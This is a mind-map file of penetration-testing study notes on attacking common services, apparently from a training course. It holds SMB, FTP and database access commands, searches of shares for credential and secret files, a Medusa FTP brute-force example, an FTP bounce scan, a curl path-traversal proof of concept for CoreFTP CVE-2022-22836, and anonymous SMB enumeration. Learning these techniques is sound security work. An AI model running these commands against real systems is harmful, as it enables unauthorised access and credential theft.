<map version="freeplane 1.12.15">
<!--To view this file, download free mind mapping software Freeplane from https://www.freeplane.org -->
<bookmarks/>
<node TEXT="Attacking common services" FOLDED="false" ID="ID_1069058323" CREATED="1793081586074" MODIFIED="1793585920904"><hook NAME="MapStyle" zoom="0.6830134">
    <properties edgeColorConfiguration="#808080ff,#ff0000ff,#0000ffff,#00ff00ff,#ff00ffff,#00ffffff,#7c0000ff,#00007cff,#007c00ff,#7c007cff,#007c7cff,#7c7c00ff" show_icon_for_attributes="true" auto_compact_layout="true" show_tags="UNDER_NODES" show_note_icons="true" fit_to_viewport="false" show_icons="BESIDE_NODES" showTagCategories="false"/>
    <tags category_separator="::"/>

<map_styles>
<stylenode LOCALIZED_TEXT="styles.root_node" STYLE="oval" UNIFORM_SHAPE="true" VGAP_QUANTITY="24 pt">
<font SIZE="24"/>
<stylenode LOCALIZED_TEXT="styles.predefined" POSITION="bottom_or_right" STYLE="bubble">
<stylenode LOCALIZED_TEXT="default" ID="ID_271890427" ICON_SIZE="12 pt" COLOR="#000000" STYLE="fork">
<arrowlink SHAPE="CUBIC_CURVE" COLOR="#000000" WIDTH="2" TRANSPARENCY="200" DASH="" FONT_SIZE="9" FONT_FAMILY="SansSerif" DESTINATION="ID_271890427" STARTARROW="NONE" ENDARROW="DEFAULT"/>
<font NAME="SansSerif" SIZE="10" BOLD="false" ITALIC="false"/>
<richcontent TYPE="DETAILS" CONTENT-TYPE="plain/auto"/>
<richcontent TYPE="NOTE" CONTENT-TYPE="plain/auto"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.details"/>
<stylenode LOCALIZED_TEXT="defaultstyle.tags">
<font SIZE="10"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.attributes">
<font SIZE="9"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.note" COLOR="#000000" BACKGROUND_COLOR="#ffffff" TEXT_ALIGN="LEFT"/>
<stylenode LOCALIZED_TEXT="defaultstyle.floating">
<edge STYLE="hide_edge"/>
<cloud COLOR="#f0f0f0" SHAPE="ROUND_RECT"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.selection" BACKGROUND_COLOR="#afd3f7" BORDER_COLOR_LIKE_EDGE="false" BORDER_COLOR="#afd3f7"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.user-defined" POSITION="bottom_or_right" STYLE="bubble">
<stylenode LOCALIZED_TEXT="styles.topic" COLOR="#18898b" STYLE="fork">
<font NAME="Liberation Sans" SIZE="10" BOLD="true"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.subtopic" COLOR="#cc3300" STYLE="fork">
<font NAME="Liberation Sans" SIZE="10" BOLD="true"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.subsubtopic" COLOR="#669900">
<font NAME="Liberation Sans" SIZE="10" BOLD="true"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.important" ID="ID_67550811">
<icon BUILTIN="yes"/>
<arrowlink COLOR="#003399" TRANSPARENCY="255" DESTINATION="ID_67550811"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.flower" COLOR="#ffffff" BACKGROUND_COLOR="#255aba" STYLE="oval" TEXT_ALIGN="CENTER" BORDER_WIDTH_LIKE_EDGE="false" BORDER_WIDTH="22 pt" BORDER_COLOR_LIKE_EDGE="false" BORDER_COLOR="#f9d71c" BORDER_DASH_LIKE_EDGE="false" BORDER_DASH="CLOSE_DOTS" MAX_WIDTH="6 cm" MIN_WIDTH="3 cm"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.AutomaticLayout" POSITION="bottom_or_right" STYLE="bubble">
<stylenode LOCALIZED_TEXT="AutomaticLayout.level.root" COLOR="#000000" STYLE="oval" SHAPE_HORIZONTAL_MARGIN="10 pt" SHAPE_VERTICAL_MARGIN="10 pt">
<font SIZE="18"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,1" COLOR="#0033ff">
<font SIZE="16"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,2" COLOR="#00b439">
<font SIZE="14"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,3" COLOR="#990000">
<font SIZE="12"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,4" COLOR="#111111">
<font SIZE="10"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,5"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,6"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,7"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,8"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,9"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,10"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,11"/>
</stylenode>
</stylenode>
</map_styles>
</hook>
<node TEXT="Interating with common services" POSITION="bottom_or_right" ID="ID_260139065" CREATED="1793081685190" MODIFIED="1793088911076">
<node TEXT="Server message block (SMB)" FOLDED="true" ID="ID_1269118116" CREATED="1793081743890" MODIFIED="1793081768139">
<node TEXT="Windows" FOLDED="true" ID="ID_345533631" CREATED="1793081782129" MODIFIED="1793081785717">
<node TEXT="GUI" FOLDED="true" ID="ID_1276177170" CREATED="1793081817675" MODIFIED="1793081824489">
<node TEXT="[WINKEY] + [R] + Example: \\192.168.220.129\Finance\" ID="ID_84556273" CREATED="1793081867204" MODIFIED="1793081907452"/>
</node>
<node TEXT="Command prompt" FOLDED="true" ID="ID_111747852" CREATED="1793081825284" MODIFIED="1793081841650">
<node TEXT="List: dir \\192.168.220.129\Finance\" ID="ID_370988911" CREATED="1793081935495" MODIFIED="1793081945661"/>
<node TEXT="Connect:" FOLDED="true" ID="ID_140830203" CREATED="1793082045813" MODIFIED="1793082050770">
<node TEXT="net use n: \\192.168.220.129\Finance" ID="ID_70817238" CREATED="1793082052613" MODIFIED="1793082088494"/>
<node TEXT="net use n: \\192.168.220.129\Finance /user:plaintext Password123" ID="ID_1872332875" CREATED="1793082110726" MODIFIED="1793082125628"/>
</node>
<node TEXT="Count" FOLDED="true" ID="ID_907880289" CREATED="1793084614748" MODIFIED="1793086048153">
<node TEXT="dir n: /a-d /s /b | find /c &quot;:\&quot;" FOLDED="true" ID="ID_757714378" CREATED="1793084620357" MODIFIED="1793084733593">
<node TEXT="n:" FOLDED="true" ID="ID_843649421" CREATED="1793084673819" MODIFIED="1793084705999">
<node TEXT="Directory or drive to search" ID="ID_654931517" CREATED="1793084706001" MODIFIED="1793084725159"/>
</node>
<node TEXT="/a-d" FOLDED="true" ID="ID_1655526857" CREATED="1793084737522" MODIFIED="1793084757562">
<node TEXT="/a is the attribute and -d means not directories" ID="ID_754448693" CREATED="1793084768368" MODIFIED="1793084770128"/>
</node>
<node TEXT="/s" FOLDED="true" ID="ID_1680446379" CREATED="1793084779071" MODIFIED="1793084784931">
<node TEXT="in a specified directory and all subdirectories" ID="ID_1957920041" CREATED="1793084815097" MODIFIED="1793084816794"/>
</node>
<node TEXT="/b" FOLDED="true" ID="ID_1819254516" CREATED="1793084823190" MODIFIED="1793084840088">
<node TEXT="&#x9;Uses bare format (no heading information or summary)" ID="ID_513872261" CREATED="1793084842279" MODIFIED="1793084844334"/>
</node>
</node>
</node>
<node TEXT="Search file name" FOLDED="true" ID="ID_592062766" CREATED="1793084886151" MODIFIED="1793084998615">
<node TEXT="dir n:\*cred* /s /b " ID="ID_50677788" CREATED="1793084894443" MODIFIED="1793084912999"/>
<node TEXT="dir n:\*secret* /s /b" ID="ID_1275269304" CREATED="1793084914072" MODIFIED="1793084925894"/>
</node>
<node TEXT="Search in files" FOLDED="true" ID="ID_1005446853" CREATED="1793085004602" MODIFIED="1793086788175">
<node TEXT="findstr /s /i cred n:\*.*" ID="ID_458459603" CREATED="1793085027374" MODIFIED="1793085028979"/>
</node>
</node>
<node TEXT="Powershell" FOLDED="true" ID="ID_62421570" CREATED="1793081842935" MODIFIED="1793081846664">
<node TEXT="List" FOLDED="true" ID="ID_1751771957" CREATED="1793085117487" MODIFIED="1793085119752">
<node TEXT="Get-ChildItem \\192.168.220.129\Finance\" ID="ID_408266360" CREATED="1793085120250" MODIFIED="1793085122211"/>
</node>
<node TEXT="Connect" FOLDED="true" ID="ID_1623697063" CREATED="1793085174603" MODIFIED="1793085177538">
<node TEXT="New-PSDrive -Name &quot;N&quot; -Root &quot;\\192.168.220.129\Finance&quot; -PSProvider &quot;FileSystem&quot;" ID="ID_1504269552" CREATED="1793085179969" MODIFIED="1793085181894"/>
<node TEXT="Need PSCredential object to provide username and password" FOLDED="true" ID="ID_191939345" CREATED="1793085306798" MODIFIED="1793085316489">
<node TEXT="$username = &apos;plaintext&apos;" ID="ID_1232717043" CREATED="1793085350304" MODIFIED="1793085463345"/>
<node TEXT="$password = &apos;Password123&apos;" ID="ID_1877120807" CREATED="1793085464134" MODIFIED="1793085478411"/>
<node TEXT="$secpassword = ConvertTo-SecureString $password -AsPlainText -Force" ID="ID_600886722" CREATED="1793085493319" MODIFIED="1793085494878"/>
<node TEXT="$cred = New-Object System.Management.Automation.PSCredential $username, $secpassword" ID="ID_1278756391" CREATED="1793085509512" MODIFIED="1793085511242"/>
<node TEXT="New-PSDrive -Name &quot;N&quot; -Root &quot;\\192.168.220.129\Finance&quot; -PSProvider &quot;FileSystem&quot; -Credential $cred" ID="ID_1234403707" CREATED="1793085528154" MODIFIED="1793085529394"/>
</node>
</node>
<node TEXT="Count (Need to change drive)" FOLDED="true" ID="ID_1616444740" CREATED="1793085563890" MODIFIED="1793085647233">
<node TEXT="C:\htb&gt; N:" ID="ID_678326310" CREATED="1793085577794" MODIFIED="1793085613109"/>
<node TEXT="N:\&gt; (Get-ChildItem -File -Recurse | Measure-Object).Count" ID="ID_458091863" CREATED="1793085580241" MODIFIED="1793085608061"/>
</node>
<node TEXT="Search file name" FOLDED="true" ID="ID_413611402" CREATED="1793085692220" MODIFIED="1793085697766">
<node TEXT="Get-ChildItem -Recurse -Path N:\ -Include *cred* -File" ID="ID_1778150591" CREATED="1793085702065" MODIFIED="1793085704293"/>
</node>
<node TEXT="Search in files" FOLDED="true" ID="ID_375581660" CREATED="1793085708590" MODIFIED="1793086772051">
<node TEXT="Get-ChildItem -Recurse -Path N:\ | Select-String &quot;cred&quot; -List" ID="ID_1940124922" CREATED="1793085924510" MODIFIED="1793085926711"/>
</node>
</node>
</node>
<node TEXT="Linux" FOLDED="true" ID="ID_1948729210" CREATED="1793081790923" MODIFIED="1793081796946">
<node TEXT="Connect/Mount" FOLDED="true" ID="ID_1327827223" CREATED="1793086123758" MODIFIED="1793086128560">
<node TEXT="Option 1" FOLDED="true" ID="ID_910454835" CREATED="1793086130420" MODIFIED="1793086135260">
<node TEXT="sudo mkdir /mnt/Finance" ID="ID_1707151587" CREATED="1793086169766" MODIFIED="1793086172322"/>
<node TEXT="sudo mount -t cifs -o username=plaintext,password=Password123,domain=. //192.168.220.129/Finance /mnt/Finance" ID="ID_1209521851" CREATED="1793086184152" MODIFIED="1793086185335"/>
</node>
<node TEXT="Option 2" FOLDED="true" ID="ID_1611102783" CREATED="1793086135884" MODIFIED="1793086139536">
<node TEXT="mount -t cifs //192.168.220.129/Finance /mnt/Finance -o credentials=/path/credentialfile" ID="ID_1342152544" CREATED="1793086280610" MODIFIED="1793086282287"/>
<node TEXT="The file credentialfile has to be structured like this:" FOLDED="true" ID="ID_223023569" CREATED="1793086295508" MODIFIED="1793086296344">
<node TEXT="username=plaintext" ID="ID_1568345838" CREATED="1793086313812" MODIFIED="1793086395366"/>
<node TEXT="password=Password123" ID="ID_644441125" CREATED="1793086395716" MODIFIED="1793086407632"/>
<node TEXT="domain=." ID="ID_1312776303" CREATED="1793086409334" MODIFIED="1793086417323"/>
</node>
</node>
<node TEXT="Note: We need to install cifs-utils to connect to an SMB share folder. To install it we can execute from the command line sudo apt install cifs-utils" ID="ID_1681358915" CREATED="1793086460413" MODIFIED="1793086462258"/>
</node>
<node TEXT="Search file name" FOLDED="true" ID="ID_89285522" CREATED="1793086502808" MODIFIED="1793086510566">
<node TEXT="find /mnt/Finance/ -name *cred*" ID="ID_1757012868" CREATED="1793086512731" MODIFIED="1793086514231"/>
</node>
<node TEXT="Search in files" FOLDED="true" ID="ID_867333762" CREATED="1793086536019" MODIFIED="1793086778175">
<node TEXT="grep -rn /mnt/Finance/ -ie cred" ID="ID_1808942119" CREATED="1793086542142" MODIFIED="1793086543407"/>
</node>
</node>
</node>
<node TEXT="Email" ID="ID_613660711" CREATED="1793081737577" MODIFIED="1793087095617">
<node TEXT="Evolution" ID="ID_984911299" CREATED="1793087097363" MODIFIED="1793087100668">
<node TEXT="Installation: sudo apt-get install evolution" ID="ID_39077287" CREATED="1793087101516" MODIFIED="1793087106092">
<node TEXT="Note: If an error appears when starting evolution indicating &quot;bwrap: Can&apos;t create file at ...&quot;, use this command to start evolution export WEBKIT_FORCE_SANDBOX=0 &amp;&amp; evolution" ID="ID_265177251" CREATED="1793087135813" MODIFIED="1793087136885"/>
</node>
<node TEXT="Connecting to IMAP and  SMTP" ID="ID_1876622232" CREATED="1793087188596" MODIFIED="1793087210339">
<node TEXT="https://www.youtube.com/watch?v=xelO2CiaSVs" ID="ID_402705432" CREATED="1793087212667" MODIFIED="1793087213959"/>
<node TEXT="We can use the domain name or IP address of the mail server. If the server uses SMTPS or IMAPS, we&apos;ll need the appropriate encryption method (TLS on a dedicated port or STARTTLS after connecting). We can use the Check for Supported Types option under authentication to confirm if the server supports our selected method." ID="ID_1669740123" CREATED="1793087452725" MODIFIED="1793087454126"/>
</node>
</node>
</node>
<node TEXT="Databases" FOLDED="true" ID="ID_506427424" CREATED="1793087526662" MODIFIED="1793087529939">
<node TEXT="MSSQL" FOLDED="true" ID="ID_895214836" CREATED="1793087616914" MODIFIED="1793087620175">
<node TEXT="Linux" FOLDED="true" ID="ID_447480420" CREATED="1793087623575" MODIFIED="1793087753165">
<node TEXT="sqsh -S 10.129.20.13 -U username -P Password123" ID="ID_1225623665" CREATED="1793087733048" MODIFIED="1793087735064"/>
</node>
<node TEXT="Windows" FOLDED="true" ID="ID_955890052" CREATED="1793087627340" MODIFIED="1793087741303">
<node TEXT="sqlcmd -S 10.129.20.13 -U username -P Password123" ID="ID_1971076332" CREATED="1793087950984" MODIFIED="1793087952715"/>
</node>
<node TEXT="GUI Application" FOLDED="true" ID="ID_524464172" CREATED="1793088231782" MODIFIED="1793088320105">
<node TEXT="Windows: https://docs.microsoft.com/en-us/sql/ssms/download-sql-server-management-studio-ssms" ID="ID_340929333" CREATED="1793088321583" MODIFIED="1793088326366"/>
<node TEXT="All platform: https://github.com/dbeaver/dbeaver" FOLDED="true" ID="ID_1376809494" CREATED="1793088330944" MODIFIED="1793088363634">
<node TEXT="download the release .deb package from https://github.com/dbeaver/dbeaver/releases and execute the following command: sudo dpkg -i dbeaver-&lt;version&gt;.deb" ID="ID_1434580390" CREATED="1793088387279" MODIFIED="1793088404291"/>
<node TEXT="Run dbeaver " FOLDED="true" ID="ID_895065660" CREATED="1793088427549" MODIFIED="1793088506853">
<node TEXT="dbeaver &amp;" ID="ID_183917970" CREATED="1793088510122" MODIFIED="1793088512097"/>
</node>
<node TEXT="Connecting to MSSQL DB using dbeaver" FOLDED="true" ID="ID_11106362" CREATED="1793088554264" MODIFIED="1793088557801">
<node TEXT="https://www.youtube.com/watch?v=gU6iQP5rFMw" ID="ID_1231784272" CREATED="1793088573293" MODIFIED="1793088574111"/>
</node>
<node TEXT="Connecting to MySQL DB using dbeaver" FOLDED="true" ID="ID_1803011845" CREATED="1793088584529" MODIFIED="1793088585348">
<node TEXT="https://www.youtube.com/watch?v=PeuWmz8S6G8" ID="ID_439448135" CREATED="1793088599184" MODIFIED="1793088601004"/>
</node>
</node>
</node>
</node>
<node TEXT="MySQL" FOLDED="true" ID="ID_1734577314" CREATED="1793087978878" MODIFIED="1793087982302">
<node TEXT="Installation: https://dev.mysql.com/doc/mysql-getting-started/en/#mysql-getting-started-installing" ID="ID_1121477213" CREATED="1793087986044" MODIFIED="1793087991912"/>
<node TEXT="Linux" FOLDED="true" ID="ID_330740306" CREATED="1793088021505" MODIFIED="1793088025618">
<node TEXT="mysql -u username -pPassword123 -h 10.129.20.13 " ID="ID_467303575" CREATED="1793088027177" MODIFIED="1793088028306"/>
</node>
<node TEXT="Windows" FOLDED="true" ID="ID_1054202009" CREATED="1793088043486" MODIFIED="1793088045421">
<node TEXT="mysql.exe -u username -pPassword123 -h 10.129.20.13" ID="ID_1559985373" CREATED="1793088046657" MODIFIED="1793088047540"/>
</node>
<node TEXT="GUI Application: https://dev.mysql.com/downloads/workbench/" ID="ID_1890264739" CREATED="1793088085372" MODIFIED="1793088091423"/>
</node>
<node TEXT="Transact-SQL statements" FOLDED="true" ID="ID_1825224268" CREATED="1793088745235" MODIFIED="1793088746837">
<node TEXT="https://learn.microsoft.com/en-us/sql/t-sql/statements/statements?view=sql-server-ver15" ID="ID_1906677750" CREATED="1793088755429" MODIFIED="1793088757079"/>
</node>
</node>
<node TEXT="Tools" FOLDED="true" ID="ID_1017146936" CREATED="1793088925855" MODIFIED="1793088929366">
<node TEXT="SMB" FOLDED="true" ID="ID_1629414427" CREATED="1793088936654" MODIFIED="1793088939405">
<node TEXT="smbclient" ID="ID_1527234589" CREATED="1793088943973" MODIFIED="1793088947874"/>
<node TEXT="CrackMapExec" ID="ID_1645378708" CREATED="1793088948578" MODIFIED="1793088954136"/>
<node TEXT="SMBMap" ID="ID_1719135349" CREATED="1793088958861" MODIFIED="1793088961889"/>
<node TEXT="Impacket" ID="ID_538580023" CREATED="1793088963339" MODIFIED="1793088967434"/>
<node TEXT="psexec.py" ID="ID_1394391586" CREATED="1793088969119" MODIFIED="1793088973467"/>
<node TEXT="smbexec.py" ID="ID_1969423125" CREATED="1793088981128" MODIFIED="1793088990878"/>
</node>
<node TEXT="FTP" FOLDED="true" ID="ID_240124975" CREATED="1793088999650" MODIFIED="1793089002398">
<node TEXT="ftp" ID="ID_1874787403" CREATED="1793089004109" MODIFIED="1793089005814"/>
<node TEXT="lftp" ID="ID_1744084537" CREATED="1793089006754" MODIFIED="1793089008425"/>
<node TEXT="ncftp" ID="ID_877403922" CREATED="1793089015813" MODIFIED="1793089018443"/>
<node TEXT="filezilla" ID="ID_374553893" CREATED="1793089020957" MODIFIED="1793089024718"/>
<node TEXT="crossftp" ID="ID_1021892386" CREATED="1793089026793" MODIFIED="1793089029606"/>
</node>
<node TEXT="Email" FOLDED="true" ID="ID_626192385" CREATED="1793089043077" MODIFIED="1793089046795">
<node TEXT="Thunderbird" ID="ID_1809325315" CREATED="1793089048336" MODIFIED="1793089058511"/>
<node TEXT="Claws" ID="ID_602241549" CREATED="1793089059203" MODIFIED="1793089061298"/>
<node TEXT="Geary" ID="ID_538251804" CREATED="1793089063100" MODIFIED="1793089076972"/>
<node TEXT="MailSpring" ID="ID_667169265" CREATED="1793089077774" MODIFIED="1793089083958"/>
<node TEXT="mutt" ID="ID_1565506781" CREATED="1793089084564" MODIFIED="1793089087075"/>
<node TEXT="mailutils" ID="ID_1759028171" CREATED="1793089088417" MODIFIED="1793089095112"/>
<node TEXT="sendEmail" ID="ID_1398292076" CREATED="1793089097000" MODIFIED="1793089100393"/>
<node TEXT="swaks" ID="ID_1016709593" CREATED="1793089101203" MODIFIED="1793089104064"/>
<node TEXT="sendmail" ID="ID_888573659" CREATED="1793089109915" MODIFIED="1793089113613"/>
</node>
<node TEXT="Databases" FOLDED="true" ID="ID_175715161" CREATED="1793089125046" MODIFIED="1793089128907">
<node TEXT="mssql-cli" ID="ID_1677109119" CREATED="1793089129860" MODIFIED="1793089182033"/>
<node TEXT="mycli" ID="ID_214678155" CREATED="1793089165451" MODIFIED="1793089196139"/>
<node TEXT="mssqlclient.py" ID="ID_1307805121" CREATED="1793089197390" MODIFIED="1793089209342"/>
<node TEXT="dbeaver" ID="ID_574949569" CREATED="1793089210290" MODIFIED="1793089217174"/>
<node TEXT="MySQL Workbench" ID="ID_390939705" CREATED="1793089217919" MODIFIED="1793089228925"/>
<node TEXT="SQL Server Management Studio or SSMS" ID="ID_1021850246" CREATED="1793089230091" MODIFIED="1793089241786"/>
</node>
</node>
</node>
<node TEXT="Best Access Control Strategies" FOLDED="true" POSITION="bottom_or_right" ID="ID_1704629412" CREATED="1793090910349" MODIFIED="1793092229279">
<node TEXT="https://authress.io/knowledge-base/academy/topics/access-control-strategies" ID="ID_1514083876" CREATED="1793091345549" MODIFIED="1793091346537"/>
</node>
<node TEXT="Attacking FTP" POSITION="bottom_or_right" ID="ID_132993746" CREATED="1793092231559" MODIFIED="1793092237524">
<node TEXT="Enumeration" FOLDED="true" ID="ID_1490187210" CREATED="1793093747227" MODIFIED="1793093750417">
<node TEXT="sudo nmap -sC -sV -p 21 192.168.2.142" FOLDED="true" ID="ID_1503010643" CREATED="1793093760059" MODIFIED="1793093762775">
<node TEXT="" FOLDED="true" ID="ID_759920855" CREATED="1793093763518" MODIFIED="1793093763518">
<node TEXT="-sC includes the ftp-anon Nmap script which checks if a FTP server allows anonymous logins. The version enumeration flag -sV provides interesting information about FTP services, such as the FTP banner, which often includes the version name." ID="ID_1695999801" CREATED="1793093786218" MODIFIED="1793093786218"/>
</node>
</node>
<node TEXT="Commands" FOLDED="true" ID="ID_1925158986" CREATED="1793093969071" MODIFIED="1793094026337">
<node TEXT="ls" ID="ID_658808522" CREATED="1793093976637" MODIFIED="1793093977977"/>
<node TEXT="cd" ID="ID_1100400481" CREATED="1793093978825" MODIFIED="1793093980104"/>
<node TEXT="get (download single file)" ID="ID_165797258" CREATED="1793093996820" MODIFIED="1793094014915"/>
<node TEXT="mget (download multiple file)" ID="ID_1350257280" CREATED="1793094032353" MODIFIED="1793094043900"/>
<node TEXT="put (upload single file)" ID="ID_1154400208" CREATED="1793094056831" MODIFIED="1793094070374"/>
<node TEXT="mput (upload multiple file)" ID="ID_1147491645" CREATED="1793094071410" MODIFIED="1793094079524"/>
<node TEXT="help (more info)" ID="ID_1027662873" CREATED="1793094080079" MODIFIED="1793094085569"/>
</node>
</node>
<node TEXT="Brute forcing" FOLDED="true" ID="ID_18469786" CREATED="1793152648397" MODIFIED="1793152665815">
<node TEXT="Medusa" FOLDED="true" ID="ID_1919316316" CREATED="1793152677283" MODIFIED="1793152680284">
<node TEXT="-u specify a single user to target" ID="ID_1186714013" CREATED="1793152681907" MODIFIED="1793152699456"/>
<node TEXT="-U provide a file with a list of usernames" ID="ID_882551927" CREATED="1793152716355" MODIFIED="1793152719705"/>
<node TEXT="-P for a file containing a list of passwords" ID="ID_1330588882" CREATED="1793152746705" MODIFIED="1793152750327"/>
<node TEXT="-M the protocol we are targeting" ID="ID_216717665" CREATED="1793152770190" MODIFIED="1793152772655"/>
<node TEXT="-h the target hostname or IP address" ID="ID_690994632" CREATED="1793152779390" MODIFIED="1793152806998"/>
<node TEXT="-n specify target port" ID="ID_1739850542" CREATED="1793159115851" MODIFIED="1793159127248"/>
<node TEXT="Example:" FOLDED="true" ID="ID_792234010" CREATED="1793152823665" MODIFIED="1793152827569">
<node TEXT="medusa -u fiona -P /usr/share/wordlists/rockyou.txt -h 10.129.203.7 -M ftp " ID="ID_128852571" CREATED="1793152828419" MODIFIED="1793152829609"/>
</node>
</node>
</node>
<node TEXT="FTP Bounce Attack" FOLDED="true" ID="ID_403877225" CREATED="1793152917784" MODIFIED="1793152919410">
<node TEXT="Uses a PORT command to trick the FTP connection into running commands and getting information from a device other than the intended server. Consider we are targetting an FTP Server FTP_DMZ exposed to the internet. Another device within the same network, Internal_DMZ, is not exposed to the internet. We can use the connection to the FTP_DMZ server to scan Internal_DMZ using the FTP Bounce attack and obtain information about the server&apos;s open ports. Then, we can use that information as part of our attack against the infrastructure." ID="ID_1771283074" CREATED="1793152965086" MODIFIED="1793153448404"/>
<node ID="ID_955126018" CREATED="1793153044909" MODIFIED="1793153066088"><richcontent TYPE="NODE">

<html>
  <head>
    
  </head>
  <body>
    <img src="../Downloads/challenge/ftp_bounce_attack.png" />
  </body>
</html>
</richcontent>
</node>
<node TEXT="The Nmap -b flag can be used to perform an FTP bounce attack:" ID="ID_506012279" CREATED="1793153415349" MODIFIED="1793153417537"/>
<node TEXT="nmap -Pn -v -n -p80 -b anonymous:password@10.10.110.213 172.17.0.2" ID="ID_750644566" CREATED="1793153419142" MODIFIED="1793153439296"/>
</node>
<node TEXT="CoreFTP before build 727 (CVE-2022-22836)" FOLDED="true" ID="ID_1060248008" CREATED="1793169103536" MODIFIED="1793169128275">
<node TEXT="curl -k -X PUT -H &quot;Host: &lt;IP&gt;&quot; --basic -u &lt;username&gt;:&lt;password&gt; --data-binary &quot;PoC.&quot; --path-as-is https://&lt;IP&gt;/../../../../../../whoops" ID="ID_409589220" CREATED="1793169155061" MODIFIED="1793169157530"/>
<node TEXT="We create a raw HTTP PUT request (-X PUT) with basic auth (--basic -u &lt;username&gt;:&lt;password&gt;), the path for the file (--path-as-is https://&lt;IP&gt;/../../../../../whoops), and its content (--data-binary &quot;PoC.&quot;) with this command. Additionally, we specify the host header (-H &quot;Host: &lt;IP&gt;&quot;) with the IP address of our target system" ID="ID_1644323542" CREATED="1793169175367" MODIFIED="1793169177553"/>
<node TEXT="The filename specified by the user (whoops) with the desired content (&quot;PoC.&quot;) now serves as the destination on the local system." ID="ID_607450585" CREATED="1793169597475" MODIFIED="1793169599277"/>
</node>
</node>
<node TEXT="Attacking SMB" POSITION="bottom_or_right" ID="ID_1326002099" CREATED="1793169677671" MODIFIED="1793169679993">
<node TEXT="Basics" FOLDED="true" ID="ID_1621068432" CREATED="1793169916375" MODIFIED="1793169955020">
<node TEXT="Modern Windows operating systems use SMB over TCP but still support the NetBIOS implementation as a failover." ID="ID_352344320" CREATED="1793169956235" MODIFIED="1793169964257"/>
<node TEXT="Samba is a Unix/Linux-based open-source implementation of the SMB protocol, allows Linux/Unix servers and Windows clients to use the same SMB services." ID="ID_1249935769" CREATED="1793169978589" MODIFIED="1793169992418"/>
<node TEXT=" MSRPC (Microsoft Remote Procedure Call). RPC provides an application developer a generic way to execute a procedure (a.k.a. a function) in a local or remote process without having to understand the network protocols used to support the communication, as specified in MS-RPCE, which defines an RPC over SMB Protocol that can use SMB Protocol named pipes as its underlying transport." ID="ID_464576013" CREATED="1793170012850" MODIFIED="1793170014927"/>
</node>
<node TEXT="Enumeration" FOLDED="true" ID="ID_201980774" CREATED="1793170143624" MODIFIED="1793170145091">
<node TEXT="Note: when targetting Windows OS, version information is usually not included as part of the Nmap scan results. Instead, Nmap will try to guess the OS version. Nmap will try to guess the OS version" ID="ID_207948278" CREATED="1793170165880" MODIFIED="1793170268988"/>
<node TEXT="sudo nmap 10.129.14.128 -sV -sC -p139,445" ID="ID_888692451" CREATED="1793170371993" MODIFIED="1793170374068"/>
</node>
<node TEXT="Misconfigurations" FOLDED="true" ID="ID_324441649" CREATED="1793170461583" MODIFIED="1793170463172">
<node TEXT="Anonymous Authentication" FOLDED="true" ID="ID_724720892" CREATED="1793170490693" MODIFIED="1793170492113">
<node TEXT="File Share" FOLDED="true" ID="ID_728165035" CREATED="1793170681827" MODIFIED="1793170683609">
<node TEXT="smbclient" FOLDED="true" ID="ID_613284036" CREATED="1793170694528" MODIFIED="1793170696062">
<node TEXT="smbclient -N -L //10.129.14.128" FOLDED="true" ID="ID_602087142" CREATED="1793170705401" MODIFIED="1793170706843">
<node TEXT="-L display a list of the server&apos;s shares" ID="ID_816316649" CREATED="1793170721159" MODIFIED="1793170723340"/>
<node TEXT="-N tell smbclient to use the null session" ID="ID_1202424597" CREATED="1793170725120" MODIFIED="1793170738080"/>
</node>
</node>
<node TEXT="Smbmap" FOLDED="true" ID="ID_883593435" CREATED="1793171031400" MODIFIED="1793171032967">
<node TEXT="[!] it provides a list of permissions for each shared folder." ID="ID_771506012" CREATED="1793171333593" MODIFIED="1793171349088"/>
<node TEXT="-r or -R recursive option" ID="ID_705386387" CREATED="1793171379732" MODIFIED="1793171390006"/>
<node TEXT="smbmap -H 10.129.14.128 -r notes" ID="ID_1640067638" CREATED="1793171440712" MODIFIED="1793171441488"/>
<node TEXT="smbmap -H 10.129.14.128 --download &quot;notes\note.txt&quot;" ID="ID_341611129" CREATED="1793171477943" MODIFIED="1793171479149"/>
<node TEXT="smbmap -H 10.129.14.128 --upload test.txt &quot;notes\test.txt&quot;" ID="ID_1285345636" CREATED="1793171491661" MODIFIED="1793171492231"/>
</node>
</node>
<node TEXT="Remote Procedure Call (RPC)" FOLDED="true" ID="ID_1829849229" CREATED="1793171514439" MODIFIED="1793171516091">
<node TEXT="rpcclient" FOLDED="true" ID="ID_1015804975" CREATED="1793171552036" MODIFIED="1793171598237">
<node TEXT="https://www.willhackforsushi.com/sec504/SMB-Access-from-Linux.pdf" ID="ID_832889506" CREATED="1793171599202" MODIFIED="1793171600084"/>
<node TEXT="https://www.samba.org/samba/docs/current/man-html/rpcclient.1.html" ID="ID_1841466587" CREATED="1793171718661" MODIFIED="1793171720119"/>
<node TEXT="execute specific functions on the SMB server to gather information or modify server attributes like a username" ID="ID_699582978" CREATED="1793171785603" MODIFIED="1793171787066"/>
<node TEXT="Example" FOLDED="true" ID="ID_734424780" CREATED="1793171808119" MODIFIED="1793171827578">
<node TEXT="rpcclient -U&apos;%&apos; 10.10.110.17" ID="ID_1513684956" CREATED="1793171829081" MODIFIED="1793171833522"/>
<node TEXT="rpcclient $&gt; enumdomusers" ID="ID_1292716898" CREATED="1793171834113" MODIFIED="1793171841461"/>
</node>
</node>
